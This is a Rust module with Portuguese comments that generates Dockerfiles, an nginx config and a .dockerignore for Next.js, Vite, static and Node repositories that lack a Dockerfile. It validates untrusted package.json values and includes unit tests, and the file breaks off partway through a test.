//! Gera o Dockerfile de um repositório que não tem um: Next.js, Vite (site estático) ou API
//! Node. Módulo puro, sem I/O: quem chama lê os arquivos do clone e grava o resultado.
//!
//! Fronteira de confiança: o package.json é de quem escreveu o repositório. Nada dele entra
//! no Dockerfile como texto livre: a versão do Node vira um inteiro, a do gerenciador de
//! pacotes e o arquivo do `start` passam por padrões estritos, e o resto são constantes.

use serde_json::Value;

/// Node usado quando o repositório não fixa nenhum. É o 24, e não o Active LTS mais novo (26):
/// o exemplo oficial de Docker do Next.js fixa o 24, e versões antigas de Next/Vite não foram
/// provadas no 26. Quem quer o 26 fixa (.nvmrc, .node-version ou engines.node).
const NODE_DEFAULT: u8 = 24;
/// Faixa aceita para um Node fixado pelo repositório: fora dela não há garantia de imagem.
const NODE_MIN: u8 = 18;
const NODE_MAX: u8 = 26;
/// Arquivo extra do plano Vite, gravado na raiz do clone ao lado do Dockerfile.
const NGINX_CONF: &str = "cais.nginx.conf";
/// Dependências que indicam uma stack que o cais não sabe construir sozinho. As do fim da
/// lista trazem o `vite` como dependência direta mas não geram um dist/ estático (têm servidor
/// ou outro diretório de saída): sem elas aqui, cairiam no plano Vite e quebrariam no COPY.
const OTHER_STACKS: [&str; 14] = [
    "nuxt",
    "astro",
    "@remix-run/dev",
    "@sveltejs/kit",
    "@angular/core",
    "react-scripts",
    "gatsby",
    "expo",
    "electron",
    "@react-router/dev",
    "@tanstack/react-start",
    "vinxi",
    "vitepress",
    "@builder.io/qwik-city",
];
const NEXT_CONFIGS: [&str; 5] =
    ["next.config.js", "next.config.mjs", "next.config.ts", "next.config.cjs", "next.config.mts"];

/// Todos os nomes que o `detect` pode pedir ao `read`: sempre fixos, nunca um caminho vindo do
/// repositório. Quem chama usa a lista para documentar e limitar o que lê do clone.
pub const PROBE_FILES: &[&str] = &[
    "Dockerfile.dockerignore",
    "package.json",
    ".nvmrc",
    ".node-version",
    "pnpm-lock.yaml",
    "yarn.lock",
    "bun.lock",
    "bun.lockb",
    "package-lock.json",
    "npm-shrinkwrap.json",
    ".npmrc",
    ".yarnrc.yml",
    "next.config.js",
    "next.config.mjs",
    "next.config.ts",
    "next.config.cjs",
    "next.config.mts",
    ".gitignore",
];

/// Dependências que gravam um banco em arquivo dentro do container.
const LOCAL_DB_DEPS: [&str; 7] = ["better-sqlite3", "sqlite3", "sqlite", "lowdb", "nedb", "level", "pouchdb"];
/// Linhas de .gitignore que denunciam dado gravado em disco pelo próprio app. O `node:sqlite`
/// não aparece no package.json; o banco ignorado no git é o sinal que sobra.
const LOCAL_DATA_IGNORES: [&str; 6] = [".sqlite", ".sqlite3", ".db", "uploads", "/data", "data/"];

/// Indício de que o app grava dados no próprio disco (banco em arquivo, uploads). Sem volume,
/// esses dados somem a cada deploy: quem chama decide se avisa. É só um indício, nunca um erro.
pub fn local_data_hint(read: &dyn Fn(&str) -> Option<String>) -> Option<String> {
    if let Some(pkg) = read("package.json").and_then(|raw| serde_json::from_str::<serde_json::Value>(&raw).ok()) {
        for section in ["dependencies", "optionalDependencies"] {
            if let Some(dep) = LOCAL_DB_DEPS.iter().find(|d| pkg[section].get(**d).is_some()) {
                return Some(format!("a dependência \"{dep}\" grava um banco em arquivo"));
            }
        }
    }
    let ignore = read(".gitignore")?;
    ignore
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#') && l.len() <= 200)
        .find(|l| LOCAL_DATA_IGNORES.iter().any(|p| l.ends_with(p) || l.trim_start_matches('/') == p.trim_matches('/')))
        .map(|l| format!("o .gitignore ignora \"{l}\", o que costuma ser banco em arquivo ou upload"))
}

#[derive(Debug, Default, Clone)]
pub struct DetectOpts<'a> {
    pub build_pack: &'a str,
    pub publish_directory: Option<&'a str>,
}

/// Decide se o build deve usar o `railpack` CLI + `docker buildx` conforme `build_pack` e disponibilidade.
pub fn should_use_railpack(build_pack: &str, auto_err: Option<&str>, railpack_available: bool) -> Result<bool, String> {
    match build_pack {
        "railpack" => {
            if railpack_available {
                Ok(true)
            } else {
                Err("build_pack 'railpack' selecionado, mas o binário 'railpack' não está instalado no servidor".into())
            }
        }
        "auto" if auto_err.is_some() && railpack_available => Ok(true),
        _ => Ok(false),
    }
}

/// Normaliza e valida um subdiretório relativo seguro (`base_directory` / `publish_directory`).
/// String vazia ou `"."` retorna `Ok("")` (raiz do repositório).
pub fn safe_subpath(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim().trim_start_matches("./").trim_end_matches('/');
    if trimmed.is_empty() || trimmed == "." {
        return Ok(String::new());
    }
    if trimmed.len() > 128 || trimmed.starts_with('/') || trimmed.contains("..") {
        return Err("caminho relativo inválido (não pode começar com '/' nem conter '..')".into());
    }
    let ok = trimmed.split('/').all(|seg| {
        !seg.is_empty() && seg != "." && seg.bytes().all(|b| b.is_ascii_alphanumeric() || b"._-".contains(&b))
    });
    if !ok {
        return Err("caminho relativo inválido (use apenas letras, números, '-', '_', '.' e '/')".into());
    }
    Ok(trimmed.to_string())
}

#[derive(Debug)]
pub struct Plan {
    /// "next" | "next-export" | "vite" | "node" | "static"
    pub kind: &'static str,
    pub dockerfile: String,
    /// (caminho relativo à raiz do clone, conteúdo)
    pub extra_files: Vec<(String, String)>,
    /// Porta em que o container escuta.
    pub port: u16,
    /// Avisos para o log do deploy.
    pub notes: Vec<String>,
}

/// `read` devolve o conteúdo de um arquivo relativo à raiz do repositório, ou None se não
/// existe. Para arquivo binário (bun.lockb) basta devolver Some com qualquer conteúdo.
///
/// `cache_scope` identifica o app e entra no id de todo cache mount do BuildKit. Os ids são
/// globais no host e o install roda os scripts do repositório como root com o cache montado
/// para escrita: com um id só, quem faz push no app A envenenaria as dependências do app B.
#[cfg(test)]
pub fn detect(read: &dyn Fn(&str) -> Option<String>, cache_scope: &str) -> Result<Plan, String> {
    detect_with_opts(read, cache_scope, &DetectOpts::default())
}

pub fn detect_with_opts(
    read: &dyn Fn(&str) -> Option<String>,
    cache_scope: &str,
    opts: &DetectOpts<'_>,
) -> Result<Plan, String> {
    // O escopo vira texto de uma linha RUN: só o alfabeto que não significa nada para o
    // Dockerfile nem para o shell, mesmo que quem chama já tenha validado o nome do app.
    let scope_ok = (1..=64).contains(&cache_scope.len())
        && cache_scope.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_');
    if !scope_ok {
        return Err("cache_scope inválido (esperado 1 a 64 caracteres de A-Z, a-z, 0-9, \"-\" e \"_\")".into());
    }
    let unsupported = |why: &str| {
        format!(
            "{why}. O cais só gera Dockerfile para Next.js, Vite (site estático), sites estáticos e API Node com script \"start\"; \
             para qualquer outra stack, adicione um Dockerfile na raiz do repositório."
        )
    };
    // O Docker dá preferência ao Dockerfile.dockerignore sobre o .dockerignore da raiz: o
    // arquivo do repositório passaria a valer no lugar do que o cais grava.
    if read("Dockerfile.dockerignore").is_some() {
        return Err(unsupported("o repositório tem Dockerfile.dockerignore mas não tem Dockerfile"));
    }

    let pub_dir = match opts.publish_directory {
        Some(p) => safe_subpath(p)?,
        None => String::new(),
    };
    let pub_copy_src = if pub_dir.is_empty() { ".".to_string() } else { pub_dir.clone() };

    let raw_pkg = read("package.json");
    if opts.build_pack == "static" && raw_pkg.is_none() {
        let d = format!(
            "# syntax=docker/dockerfile:1\n# Gerado pelo cais: site estatico puro.\nFROM nginx/nginx-unprivileged:stable-alpine\nCOPY --chmod=644 {NGINX_CONF} /etc/nginx/conf.d/default.conf\nCOPY --chown=101:101 {pub_copy_src} /usr/share/nginx/html\nEXPOSE 8080\n"
        );
        return Ok(Plan {
            kind: "static",
            dockerfile: d,
            extra_files: vec![(NGINX_CONF.to_string(), NGINX.to_string())],
            port: 8080,
            notes: vec![format!("Site estático puro: servindo '{pub_copy_src}' via nginx sem root.")],
        });
    }

    let raw = raw_pkg.ok_or_else(|| unsupported("o repositório não tem Dockerfile nem package.json"))?;
    let pkg: Value = serde_json::from_str(&raw).map_err(|e| format!("package.json inválido: {e}"))?;
    let has = |dep: &str| ["dependencies", "devDependencies"].iter().any(|k| pkg[*k].get(dep).is_some());
    let script = |name: &str| pkg["scripts"][name].as_str().filter(|s| !s.trim().is_empty());
    let need_build = |stack: &str| {
        script("build").map(|_| ()).ok_or_else(|| format!("{stack}: o package.json não tem o script \"build\""))
    };

    let mut notes = Vec::new();
    if opts.build_pack == "static" && script("build").is_none() {
        let d = format!(
            "# syntax=docker/dockerfile:1\n# Gerado pelo cais: site estatico puro.\nFROM nginx/nginx-unprivileged:stable-alpine\nCOPY --chmod=644 {NGINX_CONF} /etc/nginx/conf.d/default.conf\nCOPY --chown=101:101 {pub_copy_src} /usr/share/nginx/html\nEXPOSE 8080\n"
        );
        return Ok(Plan {
            kind: "static",
            dockerfile: d,
            extra_files: vec![(NGINX_CONF.to_string(), NGINX.to_string())],
            port: 8080,
            notes: vec![format!("Site estático puro: servindo '{pub_copy_src}' via nginx sem root.")],
        });
    }

    let node = node_major(&pkg, read, &mut notes);
    let pm = package_manager(&pkg, read, cache_scope, &mut notes)?;

    let mut d = format!(
        "# syntax=docker/dockerfile:1\n# Gerado pelo cais: o repositorio nao tem Dockerfile.\nFROM node:{node}-slim AS build\nWORKDIR /app\n# CI=true: sem perguntas interativas, e scripts \"prepare\" (husky, lefthook) costumam se desligar.\nENV CI=true\n"
    );
    let build = format!("ENV NODE_ENV=production\n{BUILD_ENV}    {} build\n", pm.run);

    if opts.build_pack == "static" {
        let out_dir = if pub_dir.is_empty() { "dist" } else { pub_dir.as_str() };
        d += &pm.install;
        d += &build;
        d += &format!(
            "RUN test -d {out_dir} || {{ echo 'cais: o build estatico nao gerou o diretorio esperado'; exit 1; }}\n\nFROM nginx/nginx-unprivileged:stable-alpine\nCOPY --chmod=644 {NGINX_CONF} /etc/nginx/conf.d/default.conf\nCOPY --from=build --chown=101:101 /app/{out_dir} /usr/share/nginx/html\nEXPOSE 8080\n"
        );
        return Ok(Plan {
            kind: "static",
            dockerfile: d,
            extra_files: vec![(NGINX_CONF.to_string(), NGINX.to_string())],
            port: 8080,
            notes: vec![format!("Build estático: servindo '/app/{out_dir}' via nginx sem root.")],
        });
    }

    if has("next") {
        need_build("Next.js")?;
        let config = NEXT_CONFIGS.iter().find_map(|f| read(f));
        let output = next_output(config.as_deref().unwrap_or(""));
        d += "ENV NEXT_TELEMETRY_DISABLED=1\n";
        d += &pm.install;
        d += &build;
        if output == Some("export") {
            let out_dir = if pub_dir.is_empty() { "out" } else { pub_dir.as_str() };
            d += &format!(
                "RUN test -f {out_dir}/index.html || {{ echo 'cais: next export nao gerou {out_dir}/index.html (verifique output: export ou adicione um Dockerfile)'; exit 1; }}\n\nFROM nginx/nginx-unprivileged:stable-alpine\nCOPY --chmod=644 {NGINX_CONF} /etc/nginx/conf.d/default.conf\nCOPY --from=build --chown=101:101 /app/{out_dir} /usr/share/nginx/html\nEXPOSE 8080\n"
            );
            notes.push("Next.js com output: \"export\": servido como site estático pelo nginx sem root.".into());
            notes.push("variáveis NEXT_PUBLIC_* são lidas no build e ficam gravadas no JavaScript público: mudou o valor, refaça o deploy; nunca ponha segredo nelas.".into());
            return Ok(Plan {
                kind: "next-export",
                dockerfile: d,
                extra_files: vec![(NGINX_CONF.to_string(), NGINX.to_string())],
                port: 8080,
                notes,
            });
        }
        if output == Some("standalone") {
            // O `cp` é o da documentação do Next: o server.js mínimo não leva public/ nem .next/static.
            d += "RUN test -f .next/standalone/server.js || { echo 'cais: .next/standalone/server.js nao foi gerado (monorepo ou outputFileTracingRoot?): adicione um Dockerfile'; exit 1; }; \\\n    cp -r .next/static .next/standalone/.next/ && if [ -d public ]; then cp -r public .next/standalone/; fi\n";
            d += &format!(
                "\nFROM node:{node}-slim\nWORKDIR /app\n{CHOWN_APP}ENV NODE_ENV=production PORT=3000 HOSTNAME=0.0.0.0\nCOPY --from=build --chown=node:node /app/.next/standalone ./\nUSER node\nEXPOSE 3000\nCMD [\"node\", \"server.js\"]\n"
            );
        } else {
            notes.push("Next.js sem output: \"standalone\": a imagem leva o projeto inteiro (com devDependencies) e roda \"next start\". Para uma imagem bem menor, ponha output: \"standalone\" no next.config.".into());
            d += &format!(
                "\nFROM node:{node}-slim\nWORKDIR /app\n{CHOWN_APP}ENV NODE_ENV=production PORT=3000 NEXT_TELEMETRY_DISABLED=1\nCOPY --from=build --chown=node:node /app ./\nUSER node\nEXPOSE 3000\nCMD [\"node\", \"node_modules/next/dist/bin/next\", \"start\", \"-H\", \"0.0.0.0\"]\n"
            );
        }
        notes.push("variáveis NEXT_PUBLIC_* são lidas no build e ficam gravadas no JavaScript público: mudou o valor, refaça o deploy; nunca ponha segredo nelas.".into());
        return Ok(Plan { kind: "next", dockerfile: d, extra_files: vec![], port: 3000, notes });
    }
    if let Some(stack) = OTHER_STACKS.iter().find(|s| has(s)) {
        return Err(unsupported(&format!("o repositório não tem Dockerfile e usa {stack}")));
    }
    // Um "start" que não é o próprio vite (dev/preview) diz que o repositório tem servidor
    // (SPA + API no mesmo pacote, ou API que só usa o vite como ferramenta): servir só o
    // dist/ pelo nginx subiria "saudável" e sem a API. Nesse caso vale o plano Node.
    let own_server = script("start").is_some_and(|s| s.split_whitespace().next() != Some("vite"));
    if has("vite") && !own_server {
        need_build("Vite")?;
        d += &pm.install;
        d += &build;
        // shortcut: saída fixa em dist/ (padrão do Vite). Evoluir para ler build.outDir se algum projeto mudar.
        // Sem o teste, um outDir diferente só apareceria como um "not found" cru do COPY. A
        // mensagem vai entre aspas simples do sh: não pode ter aspas nem nada fora do ASCII.
        d += "RUN test -f dist/index.html || { echo 'cais: o build nao gerou dist/index.html (outDir customizado ou app com servidor?): adicione um Dockerfile'; exit 1; }\n";
        // --chmod: o nginx roda sem root e precisa ler o arquivo, não importa com que modo o cais o gravou.
        d += &format!(
            "\nFROM nginx/nginx-unprivileged:stable-alpine\nCOPY --chmod=644 {NGINX_CONF} /etc/nginx/conf.d/default.conf\nCOPY --from=build /app/dist /usr/share/nginx/html\nEXPOSE 8080\n"
        );
        notes
            .push("Vite: servido como site estático (dist/) pelo nginx, com fallback de SPA para o index.html.".into());
        notes.push("variáveis VITE_* são lidas no build e ficam gravadas no JavaScript público: mudou o valor, refaça o deploy; nunca ponha segredo nelas.".into());
        let extra = vec![(NGINX_CONF.to_string(), NGINX.to_string())];
        return Ok(Plan { kind: "vite", dockerfile: d, extra_files: extra, port: 8080, notes });
    }
    let Some(start) = script("start") else {
        return Err(unsupported(
            "o repositório não tem Dockerfile e o package.json não tem Next.js, Vite nem script \"start\"",
        ));
    };
    d += &pm.install;
    if script("build").is_some() {
        d += &build;
    }
    // `node arquivo` direto tira o npm do caminho do sinal, mas não basta: como PID 1 o node
    // NÃO encerra com o SIGTERM do `docker stop` se o app não registrar um handler. Por isso o
    // cais passa --init ao `docker run`: com um init como PID 1, o sinal tem o efeito padrão.
    let mut words = start.split_whitespace();
    let cmd = match (words.next(), words.next(), words.next()) {
        (Some("node"), Some(file), None) if safe_path(file) => format!("\"node\", \"{file}\""),
        _ => {
            notes.push("o script \"start\" roda via npm, um processo a mais entre o docker e o app: o SIGTERM pode não chegar ao app e parar o container pode levar os 10 s do timeout. O cais sobe o container com --init, o que resolve na maioria dos casos; para garantir, use \"start\": \"node arquivo.js\" e trate o SIGTERM no app.".into());
            "\"npm\", \"run\", \"start\"".into()
        }
    };
    d += &format!(
        "\nFROM node:{node}-slim\nWORKDIR /app\n{CHOWN_APP}ENV NODE_ENV=production PORT=3000\nCOPY --from=build --chown=node:node /app ./\nUSER node\nEXPOSE 3000\nCMD [{cmd}]\n"
    );
    notes.push("o app precisa escutar em 0.0.0.0 na porta da variável PORT (3000); se usa outra porta fixa, ajuste o port do app no cais.".into());
    Ok(Plan { kind: "node", dockerfile: d, extra_files: vec![], port: 3000, notes })
}

/// .dockerignore padrão, usado só quando o repositório não tem o seu. É conveniência (contexto
/// menor, sem node_modules nem .next de fora), NÃO a guarda que mantém o `.git` fora da imagem:
/// um .dockerignore do próprio repositório vale no lugar deste. Quem garante isso é o cais, que
/// apaga o `.git` do clone antes do build (o config pode guardar a URL com token).
pub fn dockerignore() -> String {
    ".git\n**/node_modules\n.next\n.env*.local\n*.log\n".into()
}

/// `WORKDIR` cria o /app como root e o `COPY --chown` só muda o dono do que copia, não do
/// diretório: sem isto, o app que grava no próprio diretório (SQLite, uploads/) leva EACCES.
const CHOWN_APP: &str = "RUN chown node:node /app\n";

/// As variáveis do app chegam por secret mount (nunca por ARG/ENV, que ficam gravados na
/// imagem, nem por argv). O arquivo é o mesmo formato do --env-file: uma `CHAVE=valor` por
/// linha, valor literal. `export "$l"` não reinterpreta o conteúdo: espaço, aspas, `#` e `$`
/// passam intactos. Sem o secret (app sem variáveis), o build segue normalmente.
/// O conteúdo de um secret não entra na chave do cache do BuildKit: o ARG (passado com um
/// valor novo a cada deploy) é o que refaz o build quando só uma variável mudou.
const BUILD_ENV: &str = "ARG CAIS_DEPLOY\nRUN --mount=type=secret,id=env \\\n    if [ -f /run/secrets/env ]; then while IFS= read -r l || [ -n \"$l\" ]; do case \"$l\" in *=*) export \"$l\";; esac; done < /run/secrets/env; fi; \\\n";

/// `/assets/` é o build.assetsDir padrão do Vite (nomes com hash): cache longo, e arquivo que
/// não existe responde 404 em vez do index.html (senão um chunk antigo viria como HTML).
const NGINX: &str = r#"server {
    listen 8080;
    root /usr/share/nginx/html;
    gzip on;
    gzip_types text/css text/javascript application/javascript application/json image/svg+xml;

    location / {
        try_files $uri /index.html;
        add_header Cache-Control "no-cache";
    }
    location /assets/ {
        try_files $uri =404;
        add_header Cache-Control "public, max-age=31536000, immutable";
    }
}
"#;

// shortcut: as devDependencies ficam na imagem dos planos "node" e "next start". Podar quebra
// o que é comum: next.config que importa plugin de devDependencies, start com tsx. Evoluir
// para poda opcional por app se o tamanho da imagem incomodar (o standalone já resolve no Next).
struct Pm {
    /// Bloco que instala o gerenciador (se preciso), copia o código e instala as dependências.
    install: String,
    /// Prefixo para rodar um script do package.json.
    run: &'static str,
}

fn package_manager(
    pkg: &Value,
    read: &dyn Fn(&str) -> Option<String>,
    scope: &str,
    notes: &mut Vec<String>,
) -> Result<Pm, String> {
    // Um cache por app e por gerenciador (`scope` já validado pelo detect): ver o `detect`.
    let cache = |manager: &str, target: &str| format!("--mount=type=cache,id=cais-{scope}-{manager},target={target} ");
    // Só a versão é aproveitada do campo packageManager ("pnpm@9.15.4+sha512.abc"), e só
    // depois de validada: ela vira argumento de um RUN.
    let pinned = |name: &str| -> Result<Option<String>, String> {
        let Some(field) = pkg["packageManager"].as_str() else { return Ok(None) };
        let (manager, rest) = field.split_once('@').unwrap_or((field, ""));
        let version = rest.split('+').next().unwrap_or("");
        let ok = version.len() <= 32
            && version.starts_with(|c: char| c.is_ascii_digit())
            && version.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-');
        if !ok {
            return Err("packageManager inválido no package.json (esperado algo como \"pnpm@9.15.4\")".into());
        }
        Ok((manager == name).then(|| version.to_string()))
    };
    let npmrc = read(".npmrc").is_some();
    let assemble = |setup: &str, mount: &str, install: &str, manifests: &[&str]| {
        let copy = manifests.join(" ");
        format!("{setup}COPY {copy} ./\nRUN {mount}{install}\nCOPY . .\n")
    };

    if let Some(lock) = read("pnpm-lock.yaml") {
        let version = match pinned("pnpm")? {
            Some(v) => v,
            None => {
                // Sem versão declarada, a do formato do lockfile: v5 = pnpm 7, v6 = pnpm 8, v9 = pnpm 9 e 10.
                let format = lock.lines().find_map(|l| l.strip_prefix("lockfileVersion:")).unwrap_or("");
                let major = match format.trim().trim_matches(['\'', '"']) {
                    f if f.starts_with("5.") => "7",
                    f if f.starts_with("6.") => "8",
                    _ => "10",
                };
                notes.push(format!("package.json sem \"packageManager\": usando pnpm {major}. Declare a versão exata (ex.: \"packageManager\": \"pnpm@10.x.y\") para builds reproduzíveis."));
                major.into()
            }
        };
        let mut manifests = vec!["package.json", "pnpm-lock.yaml"];
        if npmrc {
            manifests.push(".npmrc");
        }
        return Ok(Pm {
            install: assemble(
                &format!("RUN npm install -g pnpm@{version}\n"),
                &cache("pnpm", "/var/cache/pnpm"),
                "pnpm install --frozen-lockfile --store-dir /var/cache/pnpm",
                &manifests,
            ),
            run: "pnpm run",
        });
    }
    if let Some(lock) = read("yarn.lock") {
        // O corepack lê a versão do packageManager sozinho (sem ele, entrega o Yarn 1). Desde o
        // Node 25 ele não vem mais na imagem, daí o `npm install`.
        // `--force`: a imagem do Node 25 ainda traz o Yarn 1 em /usr/local/bin e o npm se recusa
        // a sobrescrever. `&&` e não `;`: uma instalação que falha tem de ser o erro mostrado.
        let setup = "ENV COREPACK_ENABLE_DOWNLOAD_PROMPT=0\nRUN command -v corepack >/dev/null || npm install -g --force corepack && corepack enable yarn\n";
        let berry = lock.contains("__metadata:");
        if berry && pinned("yarn")?.is_none() {
            return Err("yarn.lock do Yarn 2+ sem \"packageManager\" no package.json: declare a versão (ex.: \"packageManager\": \"yarn@4.x.y\") ou adicione um Dockerfile".into());
        }
        pinned("yarn")?;
        let mut manifests = vec!["package.json", "yarn.lock"];
        if berry && read(".yarnrc.yml").is_some() {
            manifests.push(".yarnrc.yml");
        }
        if npmrc {
            manifests.push(".npmrc");
        }
        let install = match berry {
            // O linker padrão do Yarn 2+ (pnp) não cria node_modules, e o CMD é um `node` puro,
            // sem o loader do PnP: o build passaria e o container morreria ao subir. A variável
            // não mexe no yarn.lock, então o --immutable continua valendo.
            true => assemble(
                &format!("{setup}ENV YARN_NODE_LINKER=node-modules\n"),
                "",
                "yarn install --immutable",
                &manifests,
            ),
            false => assemble(
                setup,
                &cache("yarn", "/usr/local/share/.cache/yarn"),
                "yarn install --frozen-lockfile --production=false",
                &manifests,
            ),
        };
        return Ok(Pm { install, run: "yarn run" });
    }
    let has_bun_lock = read("bun.lock").is_some();
    let has_bun_lockb = read("bun.lockb").is_some();
    if has_bun_lock || has_bun_lockb {
        let version = pinned("bun")?.unwrap_or_else(|| "1".into());
        notes.push("bun.lock: o bun instala as dependências, mas o app roda com node. Se o código usa APIs do Bun, adicione um Dockerfile.".into());
        let mut manifests = vec!["package.json"];
        if has_bun_lock {
            manifests.push("bun.lock");
        }
        if has_bun_lockb {
            manifests.push("bun.lockb");
        }
        if npmrc {
            manifests.push(".npmrc");
        }
        return Ok(Pm {
            install: assemble(
                &format!("RUN npm install -g bun@{version}\n"),
                &cache("bun", "/root/.bun/install/cache"),
                "bun install --frozen-lockfile",
                &manifests,
            ),
            run: "bun run",
        });
    }
    pinned("npm")?;
    let mount = cache("npm", "/root/.npm");
    let has_pkg_lock = read("package-lock.json").is_some();
    let has_shrinkwrap = read("npm-shrinkwrap.json").is_some();
    if has_pkg_lock || has_shrinkwrap {
        let mut manifests = vec!["package.json"];
        if has_pkg_lock {
            manifests.push("package-lock.json");
        }
        if has_shrinkwrap {
            manifests.push("npm-shrinkwrap.json");
        }
        if npmrc {
            manifests.push(".npmrc");
        }
        return Ok(Pm { install: assemble("", &mount, "npm ci --no-audit --no-fund", &manifests), run: "npm run" });
    }
    notes.push(
        "nenhum lockfile no repositório: usando \"npm install\", que não é reproduzível. Faça commit do lockfile."
            .into(),
    );
    let mut manifests = vec!["package.json"];
    if npmrc {
        manifests.push(".npmrc");
    }
    Ok(Pm { install: assemble("", &mount, "npm install --no-audit --no-fund", &manifests), run: "npm run" })
}

/// Só o major, e como inteiro: é o que entra em `FROM node:<major>-slim`.
/// Ordem: .nvmrc > .node-version (fixados pelo dono) > engines.node (uma faixa) > padrão.
fn node_major(pkg: &Value, read: &dyn Fn(&str) -> Option<String>, notes: &mut Vec<String>) -> u8 {
    // Um .nvmrc que não é número ("lts/*", "node") não fixa nada: a vez passa para o .node-version.
    let pinned = [".nvmrc", ".node-version"].iter().filter_map(|f| read(f)).find_map(|s| leading_major(s.trim()));
    let wanted = match pinned {
        Some(major) => vec![major],
        None => pkg["engines"]["node"].as_str().map(range_majors).unwrap_or_default(),
    };
    match wanted.iter().copied().filter(|m| (NODE_MIN..=NODE_MAX).contains(m)).max() {
        Some(major) => major,
        None => {
            if !wanted.is_empty() {
                notes.push(format!("o repositório pede um Node fora da faixa suportada ({NODE_MIN} a {NODE_MAX}): usando o Node {NODE_DEFAULT}."));
            }
            NODE_DEFAULT
        }
    }
}

/// "v20.11.1" -> 20. Qualquer coisa que não comece com número ("lts/*", "node") -> None.
fn leading_major(s: &str) -> Option<u8> {
    let s = s.strip_prefix('v').unwrap_or(s);
    s[..s.bytes().take_while(u8::is_ascii_digit).count()].parse().ok()
}

/// Um candidato por alternativa de `engines.node`: ">=18" aceita o padrão (e ">=26", acima
/// do padrão, fica no próprio piso); "^20" e "20.x" fixam o major; ">=18 <21" fica em 20.
fn range_majors(range: &str) -> Vec<u8> {
    let num = |s: &str| leading_major(s.trim_start_matches(['=', ' ', '^', '~']));
    let pick = |alt: &str| {
        let alt = alt.trim();
        let ceil =
            alt.split_once('<').and_then(|(_, max)| Some(num(max)?.saturating_sub(u8::from(!max.starts_with('=')))));
        match alt.strip_prefix('>') {
            Some(min) => Some(num(min)?.max(NODE_DEFAULT).min(ceil.unwrap_or(u8::MAX))),
            None if alt.starts_with('<') => ceil.map(|c| c.min(NODE_DEFAULT)),
            None => num(alt),
        }
    };
    range.split("||").filter_map(pick).collect()
}

/// Valor de `output` no next.config, ignorando linhas de comentário. Um falso positivo de
/// "standalone" não passa despercebido: o build falha na checagem do server.js.
fn next_output(config: &str) -> Option<&'static str> {
    let code: String = config
        .lines()
        .map(str::trim)
        .filter(|l| !l.starts_with("//") && !l.starts_with('*') && !l.starts_with("/*"))
        .flat_map(str::chars)
        .filter(|c| !c.is_whitespace())
        .collect();
    ["standalone", "export"]
        .into_iter()
        .find(|v| ['"', '\'', '`'].iter().any(|q| code.contains(&format!("output:{q}{v}{q}"))))
}

/// Arquivo do `start` que pode ir para o CMD: relativo, sem `..`, sem nada que escape do JSON.
fn safe_path(s: &str) -> bool {
    s.len() <= 100
        && s.starts_with(|c: char| c.is_ascii_alphanumeric() || c == '.')
        && !s.contains("..")
        && s.bytes().all(|b| b.is_ascii_alphanumeric() || b"._-/".contains(&b))
}

#[cfg(test)]
mod tests {
    use super::*;

    const VITE: &str = r#"{"scripts":{"build":"tsc -b && vite build"},"dependencies":{"react":"^19"},"devDependencies":{"vite":"^7"}}"#;
    const NEXT: &str =
        r#"{"scripts":{"build":"next build","start":"next start"},"dependencies":{"next":"15.1.0","react":"^19"}}"#;
    const API: &str = r#"{"scripts":{"start":"node server.js"},"dependencies":{"express":"^5"}}"#;

    fn plan(files: &[(&str, &str)]) -> Result<Plan, String> {
        plan_scoped(files, "app")
    }

    #[test]
    fn indicio_de_dado_em_disco_vem_da_dependencia_ou_do_gitignore_e_nunca_de_app_sem_estado() {
        let hint = |files: &[(&str, &str)]| {
            let files: Vec<(String, String)> = files.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect();
            local_data_hint(&|name| files.iter().find(|(k, _)| k == name).map(|(_, v)| v.clone()))
        };
        let sqlite = r#"{"dependencies":{"next":"16","better-sqlite3":"^11"}}"#;
        assert!(hint(&[("package.json", sqlite)]).unwrap().contains("better-sqlite3"));
        // `node:sqlite` não aparece no package.json: sobra o banco ignorado no git.
        for ignore in
            ["node_modules\n*.db\n", "/data\n", "data/\n", "# banco\nstorage/app.sqlite\n", "public/uploads\n"]
        {
            assert!(hint(&[("package.json", NEXT), (".gitignore", ignore)]).is_some(), "{ignore:?}");
        }
        // App sem estado, comentário e dependência só de desenvolvimento não disparam o aviso.
        let dev = r#"{"devDependencies":{"sqlite3":"^5"}}"#;
        for files in [
            vec![("package.json", NEXT)],
            vec![("package.json", NEXT), (".gitignore", "node_modules\n.next\n# *.db\ndist\n")],
            vec![("package.json", dev)],
            vec![("package.json", "{ isto não é json")],
            vec![],
        ] {
            assert_eq!(hint(&files), None, "{files:?}");
        }
        // Arquivo hostil: linha enorme é ignorada, não processada.
        let enorme = format!("{}.db\n", "a".repeat(100_000));
        assert_eq!(hint(&[(".gitignore", &enorme)]), None);
    }

    #[test]
    fn vite_with_its_own_start_script_runs_the_server_not_nginx() {
        let pkg = r#"{"scripts":{"build":"vite build && tsc -p server","start":"node server/index.js"},"dependencies":{"hono":"^4"},"devDependencies":{"vite":"^7"}}"#;
        let p = plan(&[("package.json", pkg), ("package-lock.json", "{}")]).unwrap();
        assert_clean(&p);
        assert_eq!((p.kind, p.port), ("node", 3000));
        assert!(p.dockerfile.ends_with("CMD [\"node\", \"server/index.js\"]\n"), "{}", p.dockerfile);
        assert!(p.extra_files.is_empty() && !p.dockerfile.contains("nginx"));
        // "start" que é o próprio vite (dev/preview) continua sendo site estático.
        for start in ["vite", "vite preview --host"] {
            let pkg = format!(
                r#"{{"scripts":{{"build":"vite build","start":"{start}"}},"devDependencies":{{"vite":"^7"}}}}"#
            );
            assert_eq!(plan(&[("package.json", &pkg), ("package-lock.json", "{}")]).unwrap().kind, "vite", "{start}");
        }
    }

    fn plan_scoped(files: &[(&str, &str)], scope: &str) -> Result<Plan, String> {
        detect(&|path| files.iter().find(|(name, _)| *name == path).map(|(_, content)| content.to_string()), scope)
    }

    /// Toda linha do Dockerfile gerado começa por uma instrução que o módulo escreve (ou é
    /// continuação indentada): nada vindo do repositório abriu uma instrução nova.
    fn assert_clean(p: &Plan) {
        const STARTS: [&str; 11] = [
            "ARG CAIS_DEPLOY",
            "# ",
            "FROM node:",
            "FROM nginx/",
            "WORKDIR /app",
            "ENV ",
            "RUN ",
            "COPY ",
            "USER node",
            "EXPOSE ",
            "CMD [",
        ];
        for line in p.dockerfile.lines().filter(|l| !l.is_empty()) {
            assert!(
